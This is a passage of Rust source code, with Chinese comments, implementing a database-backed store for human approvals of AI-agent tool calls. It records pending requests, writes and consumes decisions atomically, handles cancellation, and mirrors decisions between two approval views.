            .filter(db_entities::approval_pending::Column::TenantId.eq(req.tenant_id))
            .filter(
                db_entities::approval_pending::Column::FunctionCallId
                    .eq(req.function_call_id.as_str()),
            )
            .filter(db_entities::approval_pending::Column::Id.ne(req.request_id))
            .all(conn)
            .await
            .map_err(db_err)?;
        if !replaced.is_empty() {
            {
                let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
                for row in &replaced {
                    t.answer_channels.remove(&row.id);
                }
            }
            db_entities::approval_pending::Entity::delete_many()
                .filter(
                    db_entities::approval_pending::Column::Id.is_in(replaced.iter().map(|r| r.id)),
                )
                // 已决保护（评审 I1，C2③ 并发形态）：SELECT replaced 与 DELETE 之间
                // 的窗口内并发 decide 可将行置已决——DELETE 前再验未决（条件 DELETE
                // 失败即撞唯一约束 → 重试 → C2③ 放弃分支），已决行不被物理删除
                .filter(db_entities::approval_pending::Column::DecisionJson.is_null())
                .exec(conn)
                .await
                .map_err(db_err)?;
        }
        let am = db_entities::approval_pending::ActiveModel {
            id: Set(req.request_id),
            tenant_id: Set(req.tenant_id),
            session_id: Set(req.session_id),
            owner_user_id: Set(req.owner_user_id),
            run_id: Set(req.run_id),
            function_call_id: Set(req.function_call_id),
            tool: Set(req.tool),
            preview: Set(req.preview),
            created_at: Set(req.created_at),
            // 新登记未决（同 request_id 重登记重置决定——内存版 and_modify 同款）
            decision_json: Set(None),
            decided_at: Set(None),
        };
        match existing {
            // 同 request_id 重登记：更新行（ask 文本通道保留——waiter 挂着继续有效，
            // 内存版 and_modify 不动 answer_tx 同款）
            Some(_) => {
                am.update(conn).await.map_err(db_err)?;
            }
            None => {
                am.insert(conn).await.map_err(db_err)?;
            }
        }
        Ok(())
    }

    async fn list_pending(
        &self,
        tenant_id: Uuid,
        session_id: Option<Uuid>,
    ) -> AppResult<Vec<ApprovalRequest>> {
        let mut query = db_entities::approval_pending::Entity::find()
            .filter(db_entities::approval_pending::Column::TenantId.eq(tenant_id));
        if let Some(sid) = session_id {
            query = query.filter(db_entities::approval_pending::Column::SessionId.eq(sid));
        }
        let rows = query.all(self.inner.db.conn()).await.map_err(db_err)?;
        Ok(rows.into_iter().map(pending_request_of).collect())
    }

    async fn take_decision(&self, function_call_id: &str) -> AppResult<Option<ApprovalDecision>> {
        // by_call 唯一约束全局唯一——按 id 寻址不再带租户过滤（Task 2.1：id 是
        // 全局唯一 UUID，登记侧 req.tenant_id 已随行）。CAS 取走即消费删行：决定行内
        // Some → DELETE（`WHERE decision_json IS NOT NULL`），受影响 0 行（并发已取
        // 走/行已清）→ None 幂等。取走后行必须消失——旧实现"清决定位保留行"会让
        // 已消费行以未决形态重新出现在收件箱，前端恢复再次点亮审批按钮（真机实证）。
        let conn = self.inner.db.conn();
        let row = db_entities::approval_pending::Entity::find()
            .filter(db_entities::approval_pending::Column::FunctionCallId.eq(function_call_id))
            .filter(db_entities::approval_pending::Column::DecisionJson.is_not_null())
            .one(conn)
            .await
            .map_err(db_err)?;
        let Some(row) = row else {
            // F2 批准事实传导兜底（QA item234）：窄行缺席（收场窗口/竞态丢失）但
            // approve 时已登记 resume grant（call_id → 决定）→ 从 grant 取回决定并
            // 消费（grant 单次移除）——恢复重入据此执行而非再停靠。
            let grant = {
                let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
                t.resume_grants.remove(function_call_id)
            };
            let Some((_, approval)) = grant else {
                return Ok(None);
            };
            let decision = match approval.decision {
                adk_core::ToolConfirmationDecision::Approve => ApprovalDecision::Approve {
                    answer: approval.message.clone().filter(|s| !s.trim().is_empty()),
                },
                adk_core::ToolConfirmationDecision::Deny => ApprovalDecision::Deny {
                    reason: approval
                        .message
                        .clone()
                        .unwrap_or_else(|| "User declined".into()),
                },
            };
            return Ok(Some(decision));
        };
        let decision: ApprovalDecision =
            serde_json::from_str(row.decision_json.as_deref().unwrap_or_default())
                .map_err(|e| AppError::Internal(format!("Approval decision corrupted: {e}")))?;
        let res = db_entities::approval_pending::Entity::delete_many()
            .filter(db_entities::approval_pending::Column::Id.eq(row.id))
            .filter(db_entities::approval_pending::Column::DecisionJson.is_not_null())
            .exec(conn)
            .await
            .map_err(db_err)?;
        if res.rows_affected == 0 {
            return Ok(None); // 并发已被取走（多实例/同实例竞态）：二次 None 幂等
        }
        // F2：窄行主消费面命中时同步移除 resume grant（兜底单次性——防二次 take
        // 经兜底重复返回已消费决定）。登记面在 decide_by_call（approve ③ 窄写点，
        // wake 派发恢复重入前），take_decision 只移除不再登记。
        if let Ok(mut t) = self.inner.tables.lock() {
            t.resume_grants.remove(function_call_id);
        }
        // 行已消费：ask 文本通道随之关闭（与 cancel_pending 同款——sender drop →
        // wait_answer 收 Closed，防通道悬挂）；宽视图消费侧收口（NEW-1 跨节点形态
        // ——决定在非执行节点回填时决定侧镜像桥反查不到本节点 pending 而空转，
        // 本节点 take 即补镜像：清停靠 pending + 写 adk_decisions，恢复扫描与
        // 收件箱视图同决定收敛）。命中 = 本节点确有停靠条目（跨节点形态），
        // 随手收口原生收件箱 open 请求（withdraw：关单不写 store 不唤醒）。
        let converged = {
            let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
            t.answer_channels.remove(&row.id);
            mirror_to_adk_view(&mut t, function_call_id, &decision)
        };
        if let Some((scope, fingerprint)) = converged {
            self.withdraw_native_open_request(&scope, &fingerprint, &decision)
                .await;
        }
        Ok(Some(decision))
    }

    /// F2 批准事实传导登记（QA item234）：call_id → 决定（内存 grant）。登记后
    /// 恢复重入的 wrapper take_decision 窄取空时经此兜底取回决定——批准事实
    /// 进入恢复后执行上下文的最终传导面。消费即移除（单次）；未消费的 grant
    /// 由 GC 清理流程随会话清理（幂等无害）。
    fn register_resume_grant(&self, call_id: &str, decision: &ApprovalDecision) {
        let mut t = match self.inner.tables.lock() {
            Ok(t) => t,
            Err(_) => return,
        };
        t.resume_grants.insert(
            call_id.to_string(),
            (
                adk_core::ApprovalScope::new(String::new(), String::new(), String::new()),
                tool_approval_of(decision),
            ),
        );
    }

    fn remove_resume_grant(&self, call_id: &str) {
        if let Ok(mut t) = self.inner.tables.lock() {
            t.resume_grants.remove(call_id);
        }
    }

    /// REST 回填：CAS 写 decided（不立即删行——审批桥轮询 take_decision 取走后等待
    /// 行仍在，run 结束随 cancel_pending/TTL 清理）；受影响 0 行（行已消失/决定已被
    /// 取走/已决）→ false，调用方落 4101 幂等丢弃（§4.1 竞态处理）。写成功时经双
    /// 视图联动桥镜像 adk 视图（内存宽视图，同实例 adk_pending 命中才写）。
    async fn decide(&self, request_id: Uuid, decision: ApprovalDecision) -> AppResult<bool> {
        let payload = decision_payload(&decision)?;
        let res = db_entities::approval_pending::Entity::update_many()
            .col_expr(
                db_entities::approval_pending::Column::DecisionJson,
                Expr::value(payload),
            )
            .col_expr(
                db_entities::approval_pending::Column::DecidedAt,
                Expr::value(chrono::Utc::now()),
            )
            .filter(db_entities::approval_pending::Column::Id.eq(request_id))
            .filter(db_entities::approval_pending::Column::DecisionJson.is_null())
            .exec(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        if res.rows_affected == 0 {
            return Ok(false);
        }
        // 镜像（call_id 从行反查；宽视图写不涉及库行）。镜像命中 = 本节点清了
        // 停靠 pending 而收件箱请求未必 resolve（decide_native 缺席的窄面形态）
        // ——随手收口原生 open 请求（withdraw；原生路径已终态则无害跳过）
        let call_id = db_entities::approval_pending::Entity::find_by_id(request_id)
            .one(self.inner.db.conn())
            .await
            .map_err(db_err)?
            .map(|m| m.function_call_id);
        if let Some(call_id) = call_id {
            let key = {
                let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
                mirror_to_adk_view(&mut t, &call_id, &decision)
            };
            if let Some((scope, fingerprint)) = key {
                self.withdraw_native_open_request(&scope, &fingerprint, &decision)
                    .await;
            }
        }
        Ok(true)
    }

    /// 按 call_id 写回决定（终审 F1：前端以 SSE functionCallId 寻址的真实放行入口）
    /// ——by_call 唯一约束寻址 → CAS 写 decided（查无/已决 → false，4101 幂等）。
    /// 写成功时经双视图联动桥镜像 adk 视图（无人值守恢复轮重派的修复点）。
    async fn decide_by_call(
        &self,
        function_call_id: &str,
        decision: ApprovalDecision,
    ) -> AppResult<bool> {
        // by_call 唯一约束全局唯一——寻址不带租户过滤（Task 2.1）
        let conn = self.inner.db.conn();
        let row = db_entities::approval_pending::Entity::find()
            .filter(db_entities::approval_pending::Column::FunctionCallId.eq(function_call_id))
            .one(conn)
            .await
            .map_err(db_err)?;
        let Some(row) = row else {
            return Ok(false);
        };
        let payload = decision_payload(&decision)?;
        let res = db_entities::approval_pending::Entity::update_many()
            .col_expr(
                db_entities::approval_pending::Column::DecisionJson,
                Expr::value(payload),
            )
            .col_expr(
                db_entities::approval_pending::Column::DecidedAt,
                Expr::value(chrono::Utc::now()),
            )
            .filter(db_entities::approval_pending::Column::Id.eq(row.id))
            .filter(db_entities::approval_pending::Column::DecisionJson.is_null())
            .exec(conn)
            .await
            .map_err(db_err)?;
        if res.rows_affected == 0 {
            return Ok(false);
        }
        if res.rows_affected == 0 {
            return Ok(false);
        }
        // F2 批准事实传导登记（QA item234）：窄决定写成功后登记 resume grant
        // （call_id → 决定）——恢复重入的 wrapper take_decision 窄取空时（窄行
        // 清场窗口/竞态丢失）经 grant 兜底取回批准事实并执行，不再再停靠。
        // grant 在 wake 派发恢复重入前登记（本写点），单次消费即移除。
        {
            let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
            t.resume_grants.insert(
                function_call_id.to_string(),
                (
                    adk_core::ApprovalScope::new(String::new(), String::new(), String::new()),
                    tool_approval_of(&decision),
                ),
            );
        }
        // 镜像命中 = 本节点清了停靠 pending 而收件箱请求未必 resolve（decide_native
        // 缺席/失败的窄面回退形态）——随手收口原生 open 请求（withdraw）
        let key = {
            let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
            mirror_to_adk_view(&mut t, function_call_id, &decision)
        };
        if let Some((scope, fingerprint)) = key {
            self.withdraw_native_open_request(&scope, &fingerprint, &decision)
                .await;
        }
        // decide→wake 闭环（item338 UX336 §4 High）：决定已在窄表，唤醒停靠 run
        //（goal-worker 子 run/无人值守轮形态——native 控制面双 miss 的唯一 wake 点）
        self.wake_parked_run(row.run_id.as_str()).await;
        Ok(true)
    }

    async fn pending_count(&self, tenant_id: Uuid) -> AppResult<u64> {
        db_entities::approval_pending::Entity::find()
            .filter(db_entities::approval_pending::Column::TenantId.eq(tenant_id))
            .count(self.inner.db.conn())
            .await
            .map_err(db_err)
    }

    /// 生命周期清理 pending（run 收尾/显式取消；防脏数据滞留）；行删除 + ask 文本
    /// 通道关闭（sender drop → wait_answer 收 Closed）——take 与 cancel 的竞态在行级
    /// DELETE 原子性下收口：cancel 生效后桥必取不到已清理项的决定（迟到 decide
    /// 落 false 幂等回执）。重复清理查无 → false 幂等。兄弟等待项的保全不在本方法
    /// ——run 收尾清场按 run 维度收窄（`clear_pending_approvals`）。
    async fn cancel_pending(&self, function_call_id: &str) -> AppResult<bool> {
        // by_call 唯一约束全局唯一——寻址不带租户过滤（Task 2.1）
        let conn = self.inner.db.conn();
        let row = db_entities::approval_pending::Entity::find()
            .filter(db_entities::approval_pending::Column::FunctionCallId.eq(function_call_id))
            .one(conn)
            .await
            .map_err(db_err)?;
        let Some(row) = row else {
            return Ok(false);
        };
        db_entities::approval_pending::Entity::delete_by_id(row.id)
            .exec(conn)
            .await
            .map_err(db_err)?;
        self.inner
            .tables
            .lock()
            .map_err(|_| lock_err())?
            .answer_channels
            .remove(&row.id);
        Ok(true)
    }

    /// P2 D-P2-2 对账判据：按 `(session_id, run_id)` 汇总窄表审批行 `(总行数, 已决行数)`。
    /// 无行返回 `None`（调用方回退框架 `has_decision`——governed 无窄面/纯框架形态）。
    async fn run_rows_state(
        &self,
        session_id: Uuid,
        run_id: &str,
    ) -> AppResult<Option<(u64, u64)>> {
        let rows = db_entities::approval_pending::Entity::find()
            .filter(db_entities::approval_pending::Column::SessionId.eq(session_id))
            .filter(db_entities::approval_pending::Column::RunId.eq(run_id))
            .all(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        if rows.is_empty() {
            return Ok(None);
        }
        let decided = rows.iter().filter(|m| m.decision_json.is_some()).count() as u64;
        Ok(Some((rows.len() as u64, decided)))
    }

    /// P2 D-P2-3 取消清场：删除该会话全部窄表审批行（未决 + 已决）并关闭 ask 文本通道，
    /// 同时清理本地原生收件箱内存宽视图（本会话 `adk_pending`/`adk_decisions` 条目删除、
    /// open 请求 `withdraw` 关单）——取消后 `GET /approvals` 不再出幽灵卡，迟到 approve
    /// 因窄行已不存在而落 4101 幂等回执（绝非 200/code 0 空操作）。
    async fn cancel_session_pending(&self, session_id: Uuid) -> AppResult<u64> {
        let conn = self.inner.db.conn();
        let rows = db_entities::approval_pending::Entity::find()
            .filter(db_entities::approval_pending::Column::SessionId.eq(session_id))
            .all(conn)
            .await
            .map_err(db_err)?;
        let mut deleted = 0u64;
        for row in rows {
            let res = db_entities::approval_pending::Entity::delete_many()
                .filter(db_entities::approval_pending::Column::Id.eq(row.id))
                .exec(conn)
                .await
                .map_err(db_err)?;
            deleted += res.rows_affected;
            self.inner
                .tables
                .lock()
                .map_err(|_| lock_err())?
                .answer_channels
                .remove(&row.id);
        }
        // 本地宽视图：锁内只做内存清理并收集 open 请求 id（service.withdraw 另行 await，
        // 不持锁跨 await——Tables 单锁不可重入）。
        let session_key = session_id.to_string();
        let open_ids: Vec<String> = {
            let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
            let keys: Vec<(adk_core::ApprovalScope, String)> = t
                .adk_pending
                .keys()
                .chain(t.adk_decisions.keys())
                .filter(|(scope, _)| scope.session_id == session_key)
                .cloned()
                .collect();
            for (scope, fp) in keys {
                t.adk_pending.remove(&(scope.clone(), fp.clone()));
                t.adk_decisions.remove(&(scope, fp));
            }
            t.requests
                .values()
                .filter(|r| r.is_open() && r.scope.session_id == session_key)
                .map(|r| r.id.clone())
                .collect()
        };
        match self.approval_service() {
            Some(service) => {
                for id in open_ids {
                    if let Err(e) = service
                        .withdraw(&id, Some("session cancelled".into()))
                        .await
                    {
                        tracing::warn!(
                            request_id = %id,
                            error = %e,
                            "取消会话时收口原生审批请求失败（仅卫生面，窄行已清）"
                        );
                    }
                }
            }
            None => {
                if !open_ids.is_empty() {
                    let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
                    for id in &open_ids {
                        t.requests.remove(id);
                    }
                }
            }
        }
        Ok(deleted)
    }

    /// P3 R2-1 宽视图幽灵对账（单会话）：主实现薄转发（`reconcile_session_wide_view_with`）。
    async fn reconcile_session_wide_view(
        &self,
        session_id: Uuid,
        framework_store: &dyn adk_core::ApprovalStore,
    ) -> AppResult<u64> {
        self.reconcile_session_wide_view_with(session_id, framework_store)
            .await
    }

    /// P3 R2-1 宽视图会话枚举：主实现薄转发（`wide_view_sessions_with`）。
    async fn wide_view_sessions(&self) -> Vec<Uuid> {
        self.wide_view_sessions_with().await.unwrap_or_default()
    }

    /// 等待项归属查询（Task 13 端点过滤事实源）：登记时已强制归属本实例租户。
    async fn ownership(&self, request_id: Uuid) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let row = db_entities::approval_pending::Entity::find_by_id(request_id)
            .one(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        Ok(row.map(|m| (m.tenant_id, m.owner_user_id, m.session_id)))
    }

    /// 归属查询的 call 键形态（终审 F1：approve 双寻址过滤先走此路）。by_call
    /// 全局唯一——寻址不带租户过滤（Task 2.1）。
    async fn ownership_by_call(
        &self,
        function_call_id: &str,
    ) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let row = db_entities::approval_pending::Entity::find()
            .filter(db_entities::approval_pending::Column::FunctionCallId.eq(function_call_id))
            .one(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        Ok(row.map(|m| (m.tenant_id, m.owner_user_id, m.session_id)))
    }

    /// 原生收件箱提交（工具内确认停靠 → ApprovalService.submit_call）：服务装配
    /// 时停靠调用进收件箱（REST decide 走原生决策入口、决策落宽视图 store、apply
    /// 自动唤醒停靠的 durable run）；未装配返回 false（调用方照常走窄面，行为
    /// 与原生化之前一致）。
    async fn submit_inbox(&self, call: adk_core::ApprovalCall) -> AppResult<bool> {
        let Some(service) = self.approval_service() else {
            return Ok(false);
        };
        service
            .submit_call(call)
            .await
            .map(|_| true)
            .map_err(|e| AppError::Internal(format!("native approval submit failed: {e}")))
    }

    /// 原生服务视图（attended RunConfig 装配面）。
    fn native_service(&self) -> Option<Arc<dyn adk_core::ApprovalService>> {
        self.approval_service()
    }
}

/// 行 → 契约 C 请求体（等待表库行重建 wire 内核形态）。
fn pending_request_of(m: db_entities::approval_pending::Model) -> ApprovalRequest {
    ApprovalRequest {
        request_id: m.id,
        tenant_id: m.tenant_id,
        session_id: m.session_id,
        owner_user_id: m.owner_user_id,
        run_id: m.run_id,
        function_call_id: m.function_call_id,
        tool: m.tool,
        preview: m.preview,
        created_at: m.created_at,
    }
}

/// 决定 → JSON 载荷（decision_json 列；反序列化侧 take_decision 同构往返）。
fn decision_payload(decision: &ApprovalDecision) -> AppResult<String> {
    serde_json::to_string(decision)
        .map_err(|e| AppError::Internal(format!("Approval decision serialize failed: {e}")))
}

/// 双视图联动桥（goal P2 Task 1）：窄决定镜像到 adk 视图。
///
/// 缺口实证（计划上游契约快照 ⑤）：REST 窄决定此前只写窄视图，框架恢复扫描
/// `confirmation_decision_available` → adk `has_decision`（默认实现 = 指纹不在
/// adk pending 中）对已决指纹恒 false（pending 残留）→ 恢复轮永不重派——停靠轮
/// 经 REST 决定后卡死在"空转一轮 + 永久停靠"。
///
/// 语义：以 `function_call_id` 反查 `adk_pending` 条目（同 Tables 内条目定位，
/// 键形态 request_id/call_id 与 scope+fingerprint 不同型，不互转、只定位）→
/// 命中则 `adk_decisions[(scope, fingerprint)] = ToolApproval`（answer 文本 /
/// Deny reason 经 `message` 承载——adk 侧"代替调用结果的回应"）+ 清 adk pending
/// （decide 清 pending 的 trait 语义两视图一致，恢复扫描转真阳性命中）；反查
/// 未命中（adk 视图无此 hold——纯桥接登记形态）只写窄视图不误镜像。
///
/// 原子性：Tables 单 Mutex——镜像与窄写在同一锁窗口内完成，无跨锁一致性窗口。
/// 锁内调用（decide/decide_by_call 持锁期）。
///
/// 前提：`function_call_id` 在 `adk_pending` 内唯一（UUID 键——一次调用一挂起，
/// 反查取首项 `find` 即准；重复同键挂起形态不存在，框架 call_id 生成即唯一）。
///
/// 返回被镜像条目的 (scope, fingerprint) 键：None = 反查未命中（纯桥接登记形态，
/// 只写窄视图）；Some = 宽视图已收口（decide 侧调用方忽略返回值；消费侧
/// take_decision 用它收口原生收件箱 open 请求——NEW-1 跨节点形态）。
fn mirror_to_adk_view(
    t: &mut Tables,
    function_call_id: &str,
    decision: &ApprovalDecision,
) -> Option<(adk_core::ApprovalScope, String)> {
    let found = t
        .adk_pending
        .iter()
        .find(|(_, slot)| slot.request.function_call_id.as_deref() == Some(function_call_id))
        .map(|(key, _)| key.clone());
    let key = found?;
    t.adk_pending.remove(&key);
    t.adk_decisions
        .insert(key.clone(), tool_approval_of(decision));
    Some(key)
}

/// 窄决定 → 宽视图 `ToolApproval`（镜像桥与消费侧收口共用同一映射——单源防漂移）：
/// answer 文本 / Deny reason 经 `message` 承载（adk 侧"代替调用结果的回应"，
/// 模型可见；governance.rs ToolApproval.message 语义）。
fn tool_approval_of(decision: &ApprovalDecision) -> adk_core::ToolApproval {
    match decision {
        ApprovalDecision::Approve { answer } => {
            let mut approval = adk_core::ToolApproval::approve();
            // answer=None（纯批准）不带 message；Some 经 message 承载答案文本
            if let Some(text) = answer {
                approval = approval.with_message(text.clone());
            }
            approval
        }
        ApprovalDecision::Deny { reason } => {
            adk_core::ToolApproval::deny().with_message(reason.clone())
        }
    }
}

/// 绑定会话/用户上下文的窄接口视图（for_session 产出）：与主实例共享等待表，
/// 列举/回填收敛到本会话。user_id 为视图上下文（契约 C 请求体无 user 维度，
/// V1 不参与过滤，登记 deviations）。
struct SessionScopedStore {
    inner: Arc<Inner>,
    /// 视图租户面（for_session 参数显式带入——Task 2.1 去固化租户：实例不再
    /// 携带租户，视图登记/列举的租户归属由本字段决定）。
    tenant_id: Uuid,
    session_id: Uuid,
    /// 视图上下文保留位（契约 C 请求体无 user 维度，V1 不参与过滤——Task 13 装配层
    /// 接 approval_rules 的 user 级规则匹配时启用）。
    #[allow(dead_code)]
    user_id: Uuid,
}

#[async_trait::async_trait]
impl ApprovalStore for SessionScopedStore {
    async fn record_pending(&self, mut req: ApprovalRequest) -> AppResult<()> {
        // 视图强制归属：桥侧 ctx 与视图绑定一致，双写收敛防串会话/串租户
        req.tenant_id = self.tenant_id;
        req.session_id = self.session_id;
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.record_pending(req).await
    }

    async fn list_pending(
        &self,
        _tenant_id: Uuid,
        _session_id: Option<Uuid>,
    ) -> AppResult<Vec<ApprovalRequest>> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.list_pending(self.tenant_id, Some(self.session_id))
            .await
    }

    async fn take_decision(&self, function_call_id: &str) -> AppResult<Option<ApprovalDecision>> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.take_decision(function_call_id).await
    }

    async fn decide(&self, request_id: Uuid, decision: ApprovalDecision) -> AppResult<bool> {
        // 跨会话回填拒绝与写 decided 收在同一条件 UPDATE（session 过滤进 CAS WHERE
        // ——TOCTOU 免除）；false → 4101 幂等丢弃。写成功时经双视图联动桥镜像
        // adk 视图（内存宽视图）。
        let payload = decision_payload(&decision)?;
        let res = db_entities::approval_pending::Entity::update_many()
            .col_expr(
                db_entities::approval_pending::Column::DecisionJson,
                Expr::value(payload),
            )
            .col_expr(
                db_entities::approval_pending::Column::DecidedAt,
                Expr::value(chrono::Utc::now()),
            )
            .filter(db_entities::approval_pending::Column::Id.eq(request_id))
            .filter(db_entities::approval_pending::Column::SessionId.eq(self.session_id))
            .filter(db_entities::approval_pending::Column::DecisionJson.is_null())
            .exec(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        if res.rows_affected == 0 {
            return Ok(false);
        }
        let call_id = db_entities::approval_pending::Entity::find_by_id(request_id)
            .one(self.inner.db.conn())
            .await
            .map_err(db_err)?
            .map(|m| m.function_call_id);
        if let Some(call_id) = call_id {
            // 镜像命中随手收口原生 open 请求（主实现同款——视图共享收件箱）
            let key = {
                let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
                mirror_to_adk_view(&mut t, &call_id, &decision)
            };
            if let Some((scope, fingerprint)) = key {
                ApprovalGateImpl {
                    inner: Arc::clone(&self.inner),
                }
                .withdraw_native_open_request(&scope, &fingerprint, &decision)
                .await;
            }
        }
        Ok(true)
    }

    /// 会话视图的 call 键回填（终审 F1）：by_call 唯一约束寻址 + 跨会话拒绝收在
    /// 同一 CAS 条件（session 进 WHERE）。写成功时经双视图联动桥镜像 adk 视图。
    async fn decide_by_call(
        &self,
        function_call_id: &str,
        decision: ApprovalDecision,
    ) -> AppResult<bool> {
        // by_call 唯一约束全局唯一——寻址不带租户过滤（Task 2.1）；跨会话拒绝与
        // 写 decided 收在同一条件 UPDATE（session 进 CAS WHERE——TOCTOU 免除）。
        let conn = self.inner.db.conn();
        let row = db_entities::approval_pending::Entity::find()
            .filter(db_entities::approval_pending::Column::FunctionCallId.eq(function_call_id))
            .one(conn)
            .await
            .map_err(db_err)?;
        let Some(row) = row else {
            return Ok(false);
        };
        let payload = decision_payload(&decision)?;
        let res = db_entities::approval_pending::Entity::update_many()
            .col_expr(
                db_entities::approval_pending::Column::DecisionJson,
                Expr::value(payload),
            )
            .col_expr(
                db_entities::approval_pending::Column::DecidedAt,
                Expr::value(chrono::Utc::now()),
            )
            .filter(db_entities::approval_pending::Column::Id.eq(row.id))
            .filter(db_entities::approval_pending::Column::SessionId.eq(self.session_id))
            .filter(db_entities::approval_pending::Column::DecisionJson.is_null())
            .exec(conn)
            .await
            .map_err(db_err)?;
        if res.rows_affected == 0 {
            return Ok(false);
        }
        // 镜像命中随手收口原生 open 请求（主实现同款——视图共享收件箱）
        let key = {
            let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
            mirror_to_adk_view(&mut t, function_call_id, &decision)
        };
        if let Some((scope, fingerprint)) = key {
            ApprovalGateImpl {
                inner: Arc::clone(&self.inner),
            }
            .withdraw_native_open_request(&scope, &fingerprint, &decision)
            .await;
        }
        // decide→wake 闭环（item338 UX336 §4 High）：会话视图与主实现同语义
        ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        }
        .wake_parked_run(row.run_id.as_str())
        .await;
        Ok(true)
    }

    async fn pending_count(&self, tenant_id: Uuid) -> AppResult<u64> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.pending_count(tenant_id).await
    }

    async fn cancel_pending(&self, function_call_id: &str) -> AppResult<bool> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.cancel_pending(function_call_id).await
    }

    /// P2 对账判据：会话视图固定本会话 id（run_id 由调用方给），转发主实现。
    async fn run_rows_state(
        &self,
        _session_id: Uuid,
        run_id: &str,
    ) -> AppResult<Option<(u64, u64)>> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.run_rows_state(self.session_id, run_id).await
    }

    /// P2 取消清场：视图固定本会话 id（跨会话越权在类型层免除），转发主实现。
    async fn cancel_session_pending(&self, _session_id: Uuid) -> AppResult<u64> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.cancel_session_pending(self.session_id).await
    }

    /// P3 R2-1 宽视图幽灵对账：视图与主实例共享同一收件箱/宽视图，按参数会话
    /// 转发主实现（与 ownership_* 同口径——不过滤视图 session）。
    async fn reconcile_session_wide_view(
        &self,
        session_id: Uuid,
        framework_store: &dyn adk_core::ApprovalStore,
    ) -> AppResult<u64> {
        ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        }
        .reconcile_session_wide_view_with(session_id, framework_store)
        .await
    }

    /// P3 R2-1 宽视图会话枚举：转发主实现。
    async fn wide_view_sessions(&self) -> Vec<Uuid> {
        ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        }
        .wide_view_sessions_with()
        .await
        .unwrap_or_default()
    }

    /// 会话视图归属查询：主实现三元组直接返回（session 维度一致性由视图自身
    /// decide 过滤兜底；此处不过滤 session，便于端点以 4101 语义统一判异）。
    async fn ownership(&self, request_id: Uuid) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.ownership(request_id).await
    }

    /// 会话视图归属查询的 call 键形态：主实现直接返回（口径同 ownership——
    /// 不过滤 session，端点以 4101 语义统一判异）。
    async fn ownership_by_call(
        &self,
        function_call_id: &str,
    ) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        gate.ownership_by_call(function_call_id).await
    }

    /// 原生收件箱提交（主实现薄转发——视图与主实例共享 service 与收件箱）。
    async fn submit_inbox(&self, call: adk_core::ApprovalCall) -> AppResult<bool> {
        let gate = ApprovalGateImpl {
            inner: Arc::clone(&self.inner),
        };
        tools::ApprovalStore::submit_inbox(&gate, call).await
    }
}

/// 宽接口 adk_core::ApprovalStore（governance.rs:1040，11 个必需方法 + 3 个默认方法）
/// 转发实现：pending/decide/take_decision 审批链路经同一 Tables 的 adk 侧视图（键形态
/// scope+fingerprint 与窄接口 request_id 不同型，无法无损互转——登记 deviations，双视图
/// 由联动桥 mirror_to_adk_view 条目定位桥接）；record_pending_keyed 沿 trait 默认实现，
/// take_approval override（返回完整 ToolApproval 含 message——默认 wrap take_decision
/// 丢 message，镜像桥写入的 ask 文本/Deny reason 依赖 message 到达 governed path，
/// 分叉预防）；has_decision override（恢复扫描门槛补窄表跨节点事实源——决定在非
/// 执行节点回填时宽 pending 残留，默认口径恒 false 恢复轮永不重派，NEW-1；见方法注）；
/// delegation 三方法 V1 无操作（跨节点委托仲裁延后，登记 deviations）。装入
/// RunnerConfig.approval_store 由计划 3 agent 域接线。
#[async_trait::async_trait]
impl adk_core::ApprovalStore for ApprovalGateImpl {
    /// 登记等待决定：同 (scope, fingerprint) 重复登记保留原 requested_at。
    async fn record_pending(
        &self,
        scope: &adk_core::ApprovalScope,
        request: &adk_core::ToolConfirmationRequest,
    ) -> adk_core::Result<()> {
        let key = (scope.clone(), request.fingerprint());
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        t.adk_pending.entry(key).or_insert_with(|| AdkSlot {
            request: request.clone(),
            requested_at: chrono::Utc::now(),
        });
        Ok(())
    }

    /// 列 scope 内等待项，oldest first。
    async fn pending(
        &self,
        scope: &adk_core::ApprovalScope,
    ) -> adk_core::Result<Vec<adk_core::PendingApproval>> {
        let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        let mut rows: Vec<adk_core::PendingApproval> = t
            .adk_pending
            .iter()
            .filter(|((s, _), _)| s == scope)
            .map(|((_, fp), slot)| adk_core::PendingApproval {
                fingerprint: fp.clone(),
                request: slot.request.clone(),
                requested_at: slot.requested_at,
            })
            .collect();
        rows.sort_by_key(|p| p.requested_at);
        Ok(rows)
    }

    /// 记录决定并清除 pending 条目（trait 语义：decide 清 pending，has_decision 默认
    /// 实现据此工作）。
    async fn decide(
        &self,
        scope: &adk_core::ApprovalScope,
        fingerprint: &str,
        approval: adk_core::ToolApproval,
    ) -> adk_core::Result<()> {
